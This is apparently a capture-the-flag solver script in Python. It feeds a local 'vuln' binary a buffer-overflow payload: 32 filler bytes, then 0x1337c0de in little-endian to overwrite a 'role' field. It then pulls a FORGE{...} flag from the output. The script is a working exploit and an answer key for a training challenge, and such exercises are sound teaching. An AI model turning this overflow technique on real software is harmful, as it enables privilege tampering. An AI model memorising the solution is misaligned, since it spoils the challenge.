#!/usr/bin/env python3
"""解題側：32 位元組填滿 name，接著 4 位元組以「小端序」寫入 0x1337c0de 蓋掉 role。"""
import re, struct, subprocess, sys
from pathlib import Path

d = Path(sys.argv[1] if len(sys.argv) > 1 else Path(__file__).parent / "dist")
payload = b"A" * 32 + struct.pack("<I", 0x1337C0DE) + b"\n"
out = subprocess.run([str(d / "vuln")], input=payload, capture_output=True, cwd=d).stdout.decode(errors="replace")
print(out, file=sys.stderr)
print(re.search(r"FORGE\{[^}]+\}", out).group(0))
